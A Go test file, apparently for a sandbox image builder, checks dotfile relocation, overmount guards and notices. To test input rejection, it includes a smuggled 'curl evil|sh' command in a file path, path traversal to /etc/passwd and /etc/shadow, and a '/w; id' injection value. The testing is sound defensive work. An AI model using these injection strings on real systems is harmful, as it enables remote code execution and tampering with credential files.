	for name, value := range map[string]string{"BASH_ENV": "$HOME/.bashrc", "ENV": "~/.shrc", "ZDOTDIR": "${HOME}"} {
		bad := testInputs(t, testManifest(), nil)
		bad.Harnesses = []Harness{{
			Name: "evil", Component: "evil", FragmentName: SectionHarness + "/evil", Fragment: "# 70-harness: evil\nUSER root\n",
			Env: []EnvVar{{Name: name, Value: value}, {Name: "TOOL_HOME", Value: "$HOME/.tool"}, {Name: "INPUTRC", Value: "~/.inputrc"}},
		}}
		_, err := Build(bad)
		if name == "ZDOTDIR" {
			// The relocation value replaces it before the guard runs.
			require.NoError(t, err, name)
			continue
		}
		require.Error(t, err, name)
		assert.Contains(t, err.Error(), name+"="+value, name)
		assert.Contains(t, err.Error(), "not a plain absolute path", name)
	}
}

// TestRelocateDotfileNoImageWideXDG checks no dotfile sets XDG_CONFIG_HOME:
// an image-wide value pointing at a root-owned tree made every tool that
// writes its configuration there (gh, helm, glab) fail with EACCES. tmux
// goes to /etc/tmux.conf, which tmux reads natively, generic files to
// /etc/xdg (in the default XDG_CONFIG_DIRS), and only tool-specific
// variables remain.
func TestRelocateDotfileNoImageWideXDG(t *testing.T) {
	for _, tt := range []struct {
		host, target string
		env          map[string]string
	}{
		{"~/.gitconfig", GitConfigPath, nil},
		{"~/.config/git/config", GitConfigPath, nil},
		{"~/.config/starship.toml", XDGConfigDir + "/starship.toml", map[string]string{"STARSHIP_CONFIG": XDGConfigDir + "/starship.toml"}},
		{"~/.tmux.conf", TmuxConfPath, nil},
		{"~/.config/tmux/tmux.conf", TmuxConfPath, nil},
		{"~/.inputrc", InputRCPath, map[string]string{"INPUTRC": InputRCPath}},
		{"~/.config/ghostty/config", XDGConfigDir + "/ghostty/config", nil},
		{"conf/tool.conf", XDGConfigDir + "/conf/tool.conf", nil},
		{".editorconfig", XDGConfigDir + "/editorconfig", nil},
		{"./rel.conf", XDGConfigDir + "/rel.conf", nil},
		{"/abs/extra.conf", XDGConfigDir + "/abs/extra.conf", nil},
		{"~/.config/nvim/init.lua", XDGConfigDir + "/nvim/init.lua", nil},
		{"dots/.config/git/config", GitConfigPath, nil},
		{"dots/gitconfig", GitConfigPath, nil},
		{"conf/inputrc", InputRCPath, map[string]string{"INPUTRC": InputRCPath}},
		// A project or absolute copy that keeps the .config/ layout lands
		// where XDG consumers search, like the home original would.
		{"dotfiles/.config/nvim/init.lua", XDGConfigDir + "/nvim/init.lua", nil},
		{"/work/p/dotfiles/.config/nvim/lua/plugins.lua", XDGConfigDir + "/nvim/lua/plugins.lua", nil},
		{"./dotfiles/.config/ghostty/config", XDGConfigDir + "/ghostty/config", nil},
		{"dots/.configs/x.conf", XDGConfigDir + "/dots/.configs/x.conf", nil},
	} {
		target, env := relocateDotfile(tt.host)
		assert.Equal(t, tt.target, target, tt.host)
		assert.Equal(t, tt.env, env, tt.host)
		assert.NotContains(t, env, "XDG_CONFIG_HOME", tt.host)
	}
}

// TestResolveDotfilesInputrcIncludesSystemDefaults checks the baked inputrc
// keeps the system readline defaults: INPUTRC replaces /etc/inputrc as well
// as ~/.inputrc, so the baked file starts with an include of /etc/inputrc.
func TestResolveDotfilesInputrcIncludesSystemDefaults(t *testing.T) {
	sels, _, _ := resolveDotfiles([]DotfileInput{{HostPath: "~/.inputrc", Content: "set editing-mode vi\n"}})
	require.Len(t, sels, 1)
	assert.Equal(t, "$include /etc/inputrc\nset editing-mode vi\n", sels[0].Content)
	again, _, _ := resolveDotfiles([]DotfileInput{{HostPath: "~/.inputrc", Content: sels[0].Content}})
	assert.Equal(t, sels[0].Content, again[0].Content, "an existing include is not doubled")
}

// TestResolveDotfilesRejectsDotSegments checks a host path with ".." cannot
// produce a target that escapes the relocation tree: a character class
// alone accepts "." and ".." segments, so shell.SafeAbsPath rejects them
// .
func TestResolveDotfilesRejectsDotSegments(t *testing.T) {
	sels, _, extra := resolveDotfiles([]DotfileInput{
		{HostPath: "~/../../../../etc/passwd", Content: "root::0:0::/:/bin/sh\n"},
		{HostPath: "~/.config/../../x/../../etc/shadow", Content: "x\n"},
	})
	assert.Empty(t, sels, "no traversal target is baked")
	assert.Len(t, extra, 2, "%v", extra)
	for _, n := range extra {
		assert.Contains(t, n, "unsafe image path")
	}
}

func TestResolveDotfilesDeterministicAndDedup(t *testing.T) {
	inputs := []DotfileInput{
		{HostPath: "~/.tmux.conf", Content: "set -g mouse on\n", FromAllowlist: true},         // -> /etc/tmux.conf (allowlist)
		{HostPath: "~/.config/tmux/tmux.conf", Content: "set -g history-limit 5\n"},           // also -> /etc/tmux.conf (explicit)
		{HostPath: "~/.gitconfig", Content: "[user]\n\temail = a@b.c\n", FromAllowlist: true}, // -> /etc/gitconfig
	}
	sels, notices, dedup := resolveDotfiles(inputs)
	var targets []string
	for _, s := range sels {
		targets = append(targets, s.RelocatedTo)
	}
	assert.Equal(t, []string{GitConfigPath, TmuxConfPath}, targets, "sorted by relocated_to")
	// The explicit manifest entry wins the /etc/tmux.conf collision: tmux
	// reads only one of its two files.
	assert.Equal(t, "~/.config/tmux/tmux.conf", sels[1].HostPath)
	assert.Equal(t, DotfileSourceManifest, sels[1].Source)
	assert.Equal(t, []string{"dotfiles ~/.tmux.conf and ~/.config/tmux/tmux.conf both relocate to /etc/tmux.conf; ~/.config/tmux/tmux.conf is used (manifest source wins)"}, dedup)
	assert.Equal(t, []RelocationNotice{
		{Kind: NoticeRelocated, Subject: "~/.gitconfig", To: GitConfigPath},
		{Kind: NoticeRelocated, Subject: "~/.config/tmux/tmux.conf", To: TmuxConfPath},
	}, notices, "one relocated notice per baked dotfile, without a from that repeats the subject")
	sels2, _, dedup2 := resolveDotfiles(inputs)
	assert.Equal(t, sels, sels2, "deterministic")
	assert.Equal(t, dedup, dedup2)
}

// TestDedupDotfilesTieBreak checks the dedup winner does not depend on the
// input order: an explicit entry beats an allowlist proposal, and between
// two entries of the same source the smaller host path wins.
func TestDedupDotfilesTieBreak(t *testing.T) {
	a := DotfileSelection{Source: DotfileSourceManifest, HostPath: "conf/a.conf"}
	b := DotfileSelection{Source: DotfileSourceManifest, HostPath: "conf/b.conf"}
	allow := DotfileSelection{Source: DotfileSourceAllowlist, HostPath: "~/.a"}
	assert.Equal(t, a, dedupDotfiles(a, b))
	assert.Equal(t, a, dedupDotfiles(b, a), "reversed input order")
	assert.Equal(t, a, dedupDotfiles(allow, a), "explicit wins over allowlist")
	assert.Equal(t, a, dedupDotfiles(a, allow), "explicit wins over allowlist, reversed")

	in := []DotfileInput{{HostPath: "~/.tmux.conf", Content: "one\n"}, {HostPath: "~/.config/tmux/tmux.conf", Content: "two\n"}}
	fwd, _, _ := resolveDotfiles(in)
	rev, _, _ := resolveDotfiles([]DotfileInput{in[1], in[0]})
	assert.Equal(t, fwd, rev, "the same winner for either input order")
	assert.Equal(t, "~/.config/tmux/tmux.conf", fwd[0].HostPath, "the smaller host path wins between two explicit entries")
}

// TestResolveDotfilesMergesGitConfig checks git's two configuration files
// are both kept: git reads ~/.config/git/config and then ~/.gitconfig, so
// they are concatenated into /etc/gitconfig in that order (the ~/.gitconfig
// values win) instead of one being dropped. A second
// ~/.gitconfig-style entry is still deduplicated.
func TestResolveDotfilesMergesGitConfig(t *testing.T) {
	inputs := []DotfileInput{
		{HostPath: "~/.gitconfig", Content: "[user]\n\temail = global@example.com", FromAllowlist: true},
		{HostPath: "~/.config/git/config", Content: "[user]\n\temail = xdg@example.com\n[core]\n\tpager = less\n", FromAllowlist: true},
		{HostPath: "dotfiles/gitconfig", Content: "[user]\n\tname = other\n"},
	}
	sels, notices, extra := resolveDotfiles(inputs)
	require.Len(t, sels, 1)
	got := sels[0]
	assert.Equal(t, GitConfigPath, got.RelocatedTo)
	assert.Equal(t, "dotfiles/gitconfig", got.HostPath, "the explicit entry wins the ~/.gitconfig slot")
	assert.Equal(t, []string{"~/.config/git/config"}, got.MergedFrom)
	assert.Equal(t, "# sandcast: from ~/.config/git/config\n[user]\n\temail = xdg@example.com\n[core]\n\tpager = less\n"+
		"# sandcast: from dotfiles/gitconfig\n[user]\n\tname = other\n", got.Content)
	assert.Equal(t, []RelocationNotice{
		{Kind: NoticeRelocated, Subject: "~/.config/git/config", To: GitConfigPath},
		{Kind: NoticeRelocated, Subject: "dotfiles/gitconfig", To: GitConfigPath},
	}, notices, "every baked source is reported")
	assert.Contains(t, extra, "dotfiles ~/.config/git/config and dotfiles/gitconfig are both git configuration; they are merged into /etc/gitconfig in git's order, dotfiles/gitconfig last so its values win")
	assert.Contains(t, extra, "dotfiles ~/.gitconfig and dotfiles/gitconfig both relocate to /etc/gitconfig; dotfiles/gitconfig is used (manifest source wins)")

	// A project copy that keeps the XDG layout is git's XDG file too; a
	// missing final newline does not glue the parts together.
	sels, _, _ = resolveDotfiles([]DotfileInput{
		{HostPath: "dots/.gitconfig", Content: "[a]\n\tb = 1"},
		{HostPath: "dots/.config/git/config", Content: "[a]\n\tb = 0"},
	})
	require.Len(t, sels, 1)
	assert.Equal(t, "# sandcast: from dots/.config/git/config\n[a]\n\tb = 0\n# sandcast: from dots/.gitconfig\n[a]\n\tb = 1\n", sels[0].Content)
}

func TestResolveDotfilesRedactsCredential(t *testing.T) {
	token := "ghp_" + strings.Repeat("x", 36)
	inputs := []DotfileInput{{HostPath: "~/.gitconfig", Content: "[github]\n\ttoken = " + token + "\n"}}
	sels, _, _ := resolveDotfiles(inputs)
	require.Len(t, sels, 1)
	assert.NotContains(t, sels[0].Content, token, "the credential is redacted")
	assert.Contains(t, sels[0].Content, "SANDCAST_SECRET")
}

func TestBuildReprovisionsOvermountTool(t *testing.T) {
	in := testInputs(t, testManifest(), nil)
	// git is present, but only under the overmounted home: it must be
	// reclassified as missing and re-provisioned (FR-009).
	in.Probe.Checks["git"] = probe.CheckResult{ComponentKey: "git", Status: probe.StatusPresent, Version: "2.43.0", Path: "/sandbox/.local/bin/git", Bins: []probe.BinHits{{Name: "git", Paths: []string{"/sandbox/.local/bin/git"}}}}
	p, err := Build(in)
	require.NoError(t, err)
	assert.Equal(t, ActionInstall, p.Component("git").Action, "reclassified from present to install")
	var found *RelocationNotice
	for i := range p.Relocations {
		if p.Relocations[i].Kind == NoticeReprovisioned && p.Relocations[i].Subject == "git" {
			found = &p.Relocations[i]
		}
	}
	require.NotNil(t, found, "a reprovisioned notice for git: %v", p.Relocations)
	assert.Equal(t, "/sandbox/.local/bin/git", found.From)
	assert.Equal(t, "/usr", found.To)
	// The notices are sorted by subject deterministically.
	in2 := testInputs(t, testManifest(), nil)
	in2.Probe.Checks["git"] = in.Probe.Checks["git"]
	p2, err := Build(in2)
	require.NoError(t, err)
	assert.Equal(t, p.Relocations, p2.Relocations)
}

func TestOvermountGuardRejectsBakedPathUnderHome(t *testing.T) {
	// A normal zsh plan bakes nothing under the home.
	ok := &Plan{Target: manifest.TargetOpenShell, Shell: Shell{Program: "zsh", RCPath: ZshRCPath}}
	require.NoError(t, checkOvermountGuard(ok, DefaultOvermountHome, nil))
	// A dotfile target under the home is caught; the guard is the one
	// overmount check for dotfile targets.
	bad := &Plan{Target: manifest.TargetOpenShell, Shell: Shell{Program: "zsh"},
		Dotfiles: []DotfileSelection{{HostPath: "~/.gitconfig", RelocatedTo: DefaultOvermountHome + "/.gitconfig"}}}
	err := checkOvermountGuard(bad, DefaultOvermountHome, nil)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "dotfile ~/.gitconfig")
	assert.Contains(t, err.Error(), DefaultOvermountHome)
	// The container target has no overmount, so the guard never fires.
	require.NoError(t, checkOvermountGuard(bad, "", nil))
	// A real relocation target under an overmount prefix that overlaps it
	// (.gitconfig relocates to /etc/gitconfig, which is under "/etc"). The
	// plan has no OpenShell hooks under /etc, so the dotfile is what trips.
	sels, _, _ := resolveDotfiles([]DotfileInput{{HostPath: "~/.gitconfig"}})
	err = checkOvermountGuard(&Plan{Target: manifest.TargetContainer, Shell: Shell{Program: "bash"}, Dotfiles: sels}, "/etc", nil)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "/etc/gitconfig")
	// Boundary behavior of the helper the guard uses.
	assert.True(t, UnderOvermount(DefaultOvermountHome, DefaultOvermountHome+"/.config"))
	assert.False(t, UnderOvermount(DefaultOvermountHome, XDGConfigDir+"/x"))
	assert.False(t, UnderOvermount("", DefaultOvermountHome+"/x"), "no overmount prefix means never under it")
}

// TestOvermountGuardCoversDirsAndPolicyPaths checks the guard covers every
// path the plan bakes or declares, not only the shell files and dotfiles: a
// component or harness directory under the home would be created by the
// 20-user section and then hidden by the workspace mount, and a policy path
// there would be a grant on the workspace. The overmount home
// itself, the workspace directory, stays allowed.
func TestOvermountGuardCoversDirsAndPolicyPaths(t *testing.T) {
	withGoImage := func(t *testing.T, mutate func(img *component.ImageNeeds)) Inputs {
		in := testInputs(t, testManifest(), nil)
		for _, w := range in.Wanted {
			if w.Key == "go" {
				mutate(w.Def.Image)
			}
		}
		return in
	}
	for name, mutate := range map[string]func(img *component.ImageNeeds){
		"component dir": func(img *component.ImageNeeds) {
			img.Dirs = append(img.Dirs, component.Dir{Path: DefaultOvermountHome + "/.cache/tool"})
		},
		"component read_write": func(img *component.ImageNeeds) { img.ReadWrite = append(img.ReadWrite, DefaultOvermountHome+"/.cache") },
		"component read_only": func(img *component.ImageNeeds) {
			img.ReadOnly = append(img.ReadOnly, DefaultOvermountHome+"/.local/bin")
		},
	} {
		_, err := Build(withGoImage(t, mutate))
		require.Error(t, err, name)
		assert.Contains(t, err.Error(), "lies under the overmount home /sandbox", name)
	}
	in := testInputs(t, testManifest(), nil)
	in.Harnesses = []Harness{{
		Name: "h", Component: "h", FragmentName: SectionHarness + "/h", Fragment: "# 70-harness: h\nUSER root\n",
		Dirs: []Dir{{Path: DefaultOvermountHome + "/.h", Owner: "user"}},
	}}
	_, err := Build(in)
	require.Error(t, err, "harness dir")
	assert.Contains(t, err.Error(), DefaultOvermountHome+"/.h (directory of a component or harness)")

	_, err = Build(withGoImage(t, func(img *component.ImageNeeds) {
		img.Dirs = append(img.Dirs, component.Dir{Path: DefaultOvermountHome})
	}))
	require.NoError(t, err, "the workspace directory itself is allowed")

	// The container target is never overmounted.
	m := testManifest()
	m.Targets = manifest.Targets{Container: &manifest.Target{Image: "localhost/demo"}}
	cin := testInputs(t, m, nil)
	cin.Target = manifest.TargetContainer
	for _, w := range cin.Wanted {
		if w.Key == "go" {
			w.Def.Image.Dirs = append(w.Def.Image.Dirs, component.Dir{Path: DefaultOvermountHome + "/.cache/tool"})
		}
	}
	_, err = Build(cin)
	require.NoError(t, err)
}

// TestResolveDotfilesSkipsUnsafeTarget checks that a dotfile whose relocation
// target would carry shell metacharacters is skipped with a notice rather than
// baked, so it can never inject into the generated COPY/RUN instructions
// (spec 003 US3, constitution IV).
func TestResolveDotfilesSkipsUnsafeTarget(t *testing.T) {
	inputs := []DotfileInput{
		{HostPath: "~/.config/x;curl evil|sh;", Content: "x\n"},
		{HostPath: "~/.gitconfig", Content: "[user]\n", FromAllowlist: true},
	}
	sels, _, extra := resolveDotfiles(inputs)
	// Only the safe .gitconfig is baked.
	require.Len(t, sels, 1)
	assert.Equal(t, GitConfigPath, sels[0].RelocatedTo)
	for _, s := range sels {
		assert.True(t, shell.SafeAbsPath(s.RelocatedTo), "every baked target is a safe path")
	}
	var skipped bool
	for _, n := range extra {
		if strings.Contains(n, "unsafe image path") {
			skipped = true
		}
	}
	assert.True(t, skipped, "the unsafe dotfile is reported as skipped: %v", extra)
}

func TestReprovisionOnlyForOvermountTarget(t *testing.T) {
	// A present tool under /sandbox on the container target is NOT reclassified
	// (the container target has no overmount).
	m := testManifest()
	m.Targets = manifest.Targets{Container: &manifest.Target{Image: "localhost/demo"}}
	in := testInputs(t, m, nil)
	in.Target = manifest.TargetContainer
	in.Probe.Checks["git"] = probe.CheckResult{ComponentKey: "git", Status: probe.StatusPresent, Version: "2.43.0", Path: "/sandbox/.local/bin/git", Bins: []probe.BinHits{{Name: "git", Paths: []string{"/sandbox/.local/bin/git"}}}}
	p, err := Build(in)
	require.NoError(t, err)
	assert.Equal(t, ActionSkip, p.Component("git").Action, "container target keeps the present tool")
	assert.Empty(t, p.Relocations)
}

func keysOf(us []Unresolved) []string {
	out := []string{}
	for _, u := range us {
		out = append(out, u.Key)
	}
	return out
}

func TestBuildMergesHarnessNeeds(t *testing.T) {
	in := testInputs(t, testManifest(), nil)
	in.Harnesses = []Harness{{
		Name: "claude-code", Component: "claude-code", FragmentName: SectionHarness + "/claude-code",
		Fragment:  "# 70-harness: test\nUSER root\n",
		Env:       []EnvVar{{Name: "CLAUDE_CONFIG_DIR", Value: "/opt/sandcast/claude-code"}, {Name: "GOPATH", Value: "/ignored"}},
		Dirs:      []Dir{{Path: "/opt/sandcast/claude-code", Owner: "user"}},
		ReadWrite: []string{"/opt/sandcast/claude-code"},
	}}
	p, err := Build(in)
	require.NoError(t, err)
	assert.Equal(t, []EnvVar{{Name: "CLAUDE_CONFIG_DIR", Value: "/opt/sandcast/claude-code"}, {Name: "GOPATH", Value: "/opt/go"}, {Name: UVPythonDirVar, Value: UVPythonDir}, {Name: "ZDOTDIR", Value: ZDotDir}}, p.Image.Env, "component env wins on a clash; relocation ZDOTDIR is added")
	assert.Contains(t, p.Image.Dirs, Dir{Path: "/opt/sandcast/claude-code", Owner: "user"})
	assert.Contains(t, p.Policy, "/opt/sandcast/claude-code")
	require.Len(t, p.Harnesses, 1)
	b, err := Encode(p)
	require.NoError(t, err)
	back, err := Decode(b, "plan.yaml")
	require.NoError(t, err)
	assert.Equal(t, p.Harnesses, back.Harnesses)
}

func TestSelectAddsGitForHarnessPlugins(t *testing.T) {
	comps, err := component.LoadDir(testComponents, component.TierShipped, "components")
	require.NoError(t, err)
	set := component.NewSet(comps)
	m := testManifest()
	m.Components = []manifest.ComponentRef{{Key: "go"}}
	m.Harnesses = []manifest.HarnessRef{{Name: "claude-code", Plugins: []manifest.Extension{{Name: "x@m", Source: "o/r"}}}}
	wanted, notices := Select(m, set, manifest.TargetOpenShell, map[string]string{"claude-code": "claude-code"})
	var git *Wanted
	for i := range wanted {
		if wanted[i].Key == "git" {
			git = &wanted[i]
		}
	}
	require.NotNil(t, git, "git is added for plugin marketplaces")
	assert.True(t, git.Implicit)
	assert.Contains(t, strings.Join(notices, "\n"), "marketplace")

	m.Harnesses[0].Plugins = nil
	wanted, _ = Select(m, set, manifest.TargetOpenShell, map[string]string{"claude-code": "claude-code"})
	for _, w := range wanted {
		assert.NotEqual(t, "git", w.Key, "no plugins, no implicit git")
	}
}

// TestBuildUsesBaseImageOvermountHome checks the overmount home is a
// property of the base image: a registry entry's overmount_home reaches the
// plan, which records it and applies it to the re-provisioning and the
// guard; the OpenShell default is /sandbox, and the container target has
// none.
func TestBuildUsesBaseImageOvermountHome(t *testing.T) {
	in := testInputs(t, testManifest(), nil)
	in.BaseImage.OvermountHome = "/workspace"
	in.Probe.Checks["git"] = probe.CheckResult{ComponentKey: "git", Status: probe.StatusPresent, Version: "2.43.0", Path: "/workspace/.local/bin/git", Bins: []probe.BinHits{{Name: "git", Paths: []string{"/workspace/.local/bin/git"}}}}
	for _, w := range in.Wanted {
		if w.Key == "go" {
			w.Def.Image.Dirs = append(w.Def.Image.Dirs, component.Dir{Path: DefaultOvermountHome + "/.cache/tool"})
		}
	}
	p, err := Build(in)
	require.NoError(t, err, "a /sandbox path is fine when the workspace is mounted elsewhere")
	assert.Equal(t, "/workspace", p.BaseImage.OvermountHome)
	assert.Equal(t, "/workspace", OvermountPrefix(p))
	assert.Equal(t, ActionInstall, p.Component("git").Action, "a tool only under the overmount home is re-provisioned")

	bad := testInputs(t, testManifest(), nil)
	bad.BaseImage.OvermountHome = "/workspace"
	for _, w := range bad.Wanted {
		if w.Key == "go" {
			w.Def.Image.Dirs = append(w.Def.Image.Dirs, component.Dir{Path: "/workspace/.cache/tool"})
		}
	}
	_, err = Build(bad)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "lies under the overmount home /workspace")

	def, err := Build(testInputs(t, testManifest(), nil))
	require.NoError(t, err)
	assert.Equal(t, DefaultOvermountHome, def.BaseImage.OvermountHome, "the default is recorded")

	m := testManifest()
	m.Targets = manifest.Targets{Container: &manifest.Target{Image: "localhost/demo"}}
	cin := testInputs(t, m, nil)
	cin.Target = manifest.TargetContainer
	cin.BaseImage.OvermountHome = "/workspace"
	cp, err := Build(cin)
	require.NoError(t, err)
	assert.Empty(t, cp.BaseImage.OvermountHome, "the container target is never overmounted")
	assert.Empty(t, OvermountPrefix(cp))

	unsafe := testInputs(t, testManifest(), nil)
	unsafe.BaseImage.OvermountHome = "/w; id"
	_, err = Build(unsafe)
	require.Error(t, err)
	assert.Contains(t, err.Error(), `base image overmount_home "/w; id" must be an absolute path`, "the registry rule, with its one message")

	// A plan.yaml written before the field existed reads as the default.
	old := &Plan{Target: manifest.TargetOpenShell}
	assert.Equal(t, DefaultOvermountHome, OvermountPrefix(old))
}

// TestReprovisionTargets checks the persistent location a re-provision
// notice names for each installer kind: the mise data directory, /usr for a
// system package, /opt/<key> for a script or fragment (FR-009).
func TestReprovisionTargets(t *testing.T) {
	in := testInputs(t, testManifest(), nil)
	for _, key := range []string{"go", "git", "mytool"} {
		in.Probe.Checks[key] = probe.CheckResult{ComponentKey: key, Status: probe.StatusPresent, Version: "1.0", Path: DefaultOvermountHome + "/.local/bin/" + key,
			Bins: []probe.BinHits{{Name: key, Paths: []string{DefaultOvermountHome + "/.local/bin/" + key}}}}
	}
	p, err := Build(in)
	require.NoError(t, err)
	to := map[string]string{}
	for _, r := range p.Relocations {
		if r.Kind == NoticeReprovisioned {
			to[r.Subject] = r.To
		}
	}
	assert.Equal(t, map[string]string{"go": MiseDataDir, "git": "/usr", "mytool": "/opt/mytool"}, to)
	assert.Contains(t, p.Notices, "component go was found only under /sandbox/.local/bin/go (hidden once the workspace is mounted over the home); it is provisioned to /opt/mise instead")
}

func TestRelocationNoticeString(t *testing.T) {
	assert.Equal(t, "~/.gitconfig relocated to /etc/gitconfig so it survives the workspace mount over the home",
		RelocationNotice{Kind: NoticeRelocated, Subject: "~/.gitconfig", To: GitConfigPath}.String())
	assert.Equal(t, "component rg was found only under /sandbox/bin/rg (hidden once the workspace is mounted over the home); it is provisioned to /usr instead",
		RelocationNotice{Kind: NoticeReprovisioned, Subject: "rg", From: "/sandbox/bin/rg", To: "/usr"}.String())
	assert.Equal(t, "component rg was found only under /sandbox/bin/rg (hidden once the workspace is mounted over the home); no definition or fragment can provision it, so it is unresolved",
		RelocationNotice{Kind: NoticeHidden, Subject: "rg", From: "/sandbox/bin/rg"}.String())
}

// TestBuildShFallbackNotice checks a login shell that is neither zsh nor
// bash yields the minimal default and the notice that says so (FR-011).
func TestBuildShFallbackNotice(t *testing.T) {
	m := testManifest()
	m.Shell = nil
	m.Components = []manifest.ComponentRef{{Key: "git"}}
	in := testInputs(t, m, nil)
	in.Probe.Facts.Shells = []string{"/bin/sh"}
	p, err := Build(in)
	require.NoError(t, err)
	require.Equal(t, "sh", ShellKind(p))
	assert.Contains(t, p.Notices, "the login shell is neither zsh nor bash; the image uses /bin/sh with a minimal baked default (/etc/profile.d/sandcast.sh) and the curated shell is not applied")
}

// TestBakedPathsPerShellKind checks the guard sees the files each shell kind
// bakes, and the OpenShell hooks only for the OpenShell target.
func TestBakedPathsPerShellKind(t *testing.T) {
	paths := func(p *Plan) []string {
		var out []string
		for _, bp := range bakedPaths(p, nil) {
			out = append(out, bp.path)
		}
		return out
	}
	zsh := paths(&Plan{Target: manifest.TargetOpenShell, Shell: Shell{Program: "zsh", RCPath: ZshRCPath}})
	assert.Subset(t, zsh, append(slices.Clone(ZshEnvPaths), ZDotDir, ZshRCPath, LoginHookPath, RedirectHome))
	bash := paths(&Plan{Target: manifest.TargetOpenShell, Shell: Shell{Program: "bash"}})
	assert.Subset(t, bash, []string{ShellLoginPath, BashRCPath, LoginHookPath})
	assert.NotContains(t, bash, ZDotDir)
	sh := paths(&Plan{Target: manifest.TargetContainer, Shell: Shell{Program: "none"}})
	assert.Equal(t, []string{ProfileScriptPath, ShLoginPath}, sh, "no hooks for the container target")
	withAll := paths(&Plan{Target: manifest.TargetContainer, Shell: Shell{Program: "none"},
		Dotfiles: []DotfileSelection{{RelocatedTo: GitConfigPath}}, Image: ImageSetup{Dirs: []Dir{{Path: "/opt/go"}}}})
	assert.Subset(t, withAll, []string{GitConfigPath, "/opt/go"})
	// A bash image whose base image ships zsh gets the zshenv block too, so
	// a zsh the user starts never reads a workspace .zshrc.
	withZsh := paths(&Plan{Target: manifest.TargetOpenShell, Shell: Shell{Program: "bash"}, ImageFacts: ImageFacts{Shells: []string{"/bin/bash", "/usr/bin/zsh"}}})
	assert.Subset(t, withZsh, append(slices.Clone(ZshEnvPaths), ZDotDir))
}

// TestHomeRCNotices checks the home rc notice is reported for the container
// target only: in OpenShell images no shell reads a startup file from the
// home, so a base image rc that resets PATH has no effect there.
func TestHomeRCNotices(t *testing.T) {
	facts := probe.Facts{User: probe.User{Home: "/sandbox"}, HomeRCResetsPath: []string{".bashrc", ".profile"}}
	assert.Equal(t, []string{
		"home-rc-path: image: /sandbox/.bashrc resets PATH; bash sessions that read it lose the directories set before it",
		"home-rc-path: image: /sandbox/.profile resets PATH; bash sessions that read it lose the directories set before it",
	}, homeRCNotices(facts, manifest.TargetContainer))
	assert.Empty(t, homeRCNotices(facts, manifest.TargetOpenShell), "no OpenShell session reads a home rc file")
	assert.Empty(t, homeRCNotices(probe.Facts{}, manifest.TargetContainer))
}

// TestHomeRCNoticesPerTarget: the container target keeps the base image
// user, whose rc files a directly started bash reads, so the plan reports
// each one that resets PATH; the OpenShell target reports none, because no
// shell there reads a home rc file (the probe fact stays in the image
// facts). A created final user never applies: only the OpenShell target
// creates one.
func TestHomeRCNoticesPerTarget(t *testing.T) {
	m := testManifest()
	m.Targets = manifest.Targets{Container: &manifest.Target{Image: "localhost/demo"}}
	in := testInputs(t, m, nil)
	in.Target = manifest.TargetContainer
	p, err := Build(in)
	require.NoError(t, err)
	require.False(t, p.FinalUser.Created)
	assert.Contains(t, strings.Join(p.Notices, "\n"), "home-rc-path: image: /sandbox/.bashrc resets PATH; bash sessions that read it lose the directories set before it")

	p, err = Build(testInputs(t, testManifest(), nil))
	require.NoError(t, err)
	assert.Equal(t, []string{".bashrc"}, p.ImageFacts.HomeRCResetsPath, "the fact is kept")
	assert.NotContains(t, strings.Join(p.Notices, "\n"), "home-rc-path", "no notice for the OpenShell target")
}

func TestFactsOfCopiesHomeRCResetsPath(t *testing.T) {
	f := factsOf(probe.Facts{HomeRCResetsPath: []string{".bashrc"}})
	assert.Equal(t, []string{".bashrc"}, f.HomeRCResetsPath)
	assert.Nil(t, factsOf(probe.Facts{}).HomeRCResetsPath)
}

// TestDeclaredBins covers FR-018 in the plan: an undefined component with a
// stored fragment uses its declared binaries for the check, and declared
// binaries take part in the conflict check.
func TestDeclaredBins(t *testing.T) {
	stored := map[string]StoredFragment{"helix": {Key: "helix", Source: ".sandcast/fragments/helix.containerfile", Body: "RUN true\n"}}
	m := testManifest()
	m.Components = append(m.Components, manifest.ComponentRef{Key: "helix", Optional: true, Bins: []string{"hx", "hx-lsp"}})
	p, err := Build(testInputs(t, m, stored))
	require.NoError(t, err)
	c := p.Component("helix")
	require.NotNil(t, c)
	assert.Equal(t, []string{"hx", "hx-lsp"}, c.Bins)
	assert.Equal(t, "command -v hx && command -v hx-lsp", c.Check.Command)
	assert.Empty(t, p.Conflicts)

	m = testManifest()
	m.Components = append(m.Components, manifest.ComponentRef{Key: "helix", Optional: true})
	p, err = Build(testInputs(t, m, stored))
	require.NoError(t, err)
	assert.Equal(t, "command -v helix", p.Component("helix").Check.Command, "without bins the key is checked")

	m = testManifest()
	m.Components = append(m.Components, manifest.ComponentRef{Key: "my-git", Optional: true, Bins: []string{"git"}})
	p, err = Build(testInputs(t, m, map[string]StoredFragment{"my-git": {Key: "my-git", Source: "x", Body: "RUN true\n"}}))
	require.NoError(t, err)
	require.Len(t, p.Conflicts, 1)
	assert.Equal(t, component.Conflict{Binary: "git", Components: []string{"git", "my-git"}}, p.Conflicts[0])
}

// TestBuildHiddenSessionPathDirNotice checks a base image PATH directory
// under the overmount home never reaches the session environment script
// (P1 of the reconciliation review: the workspace mounted there may come
// from an untrusted project, and Ubuntu's system bashrc calls groups by
// name) nor the image PATH that the OpenShell default agent inherits (I1 of
// the round 2 review), and that the plan says so once per directory; a
// directory outside the home is kept, in the base image's order, and the
// container target reports nothing and keeps the base image's PATH.
func TestBuildHiddenSessionPathDirNotice(t *testing.T) {
	in := testInputs(t, testManifest(), nil)
	in.Probe.Facts.Path = []string{"/sandbox/.venv/bin", "/usr/local/bin", "/usr/bin", "/bin", "/sandbox/.local/bin", "/usr/local/go/bin"}
	p, err := Build(in)
	require.NoError(t, err)
	assert.Contains(t, p.Notices, "workspace-path: image: base image PATH directory /sandbox/.venv/bin lies under the overmount home /sandbox and is left out of the image PATH and the session PATH; a tool there is hidden once the workspace is mounted, and a virtual environment there joins the PATH only when it is activated")
	assert.Contains(t, strings.Join(p.Notices, "\n"), "/sandbox/.local/bin lies under the overmount home")
	assert.Equal(t, 1, strings.Count(strings.Join(p.Notices, "\n"), "/sandbox/.venv/bin lies under"), "once per directory")
	script := SessionEnvScriptFor(p)
	assert.NotContains(t, script, "/sandbox/.venv/bin")
	assert.NotContains(t, script, "/sandbox/.local/bin")
	assert.Contains(t, script, "/usr/local/go/bin")
	assert.Contains(t, p.Image.Env, EnvVar{Name: "PATH", Value: "/usr/local/bin:/usr/bin:/bin:/usr/local/go/bin"}, "the image PATH without the hidden directories")

	m := testManifest()
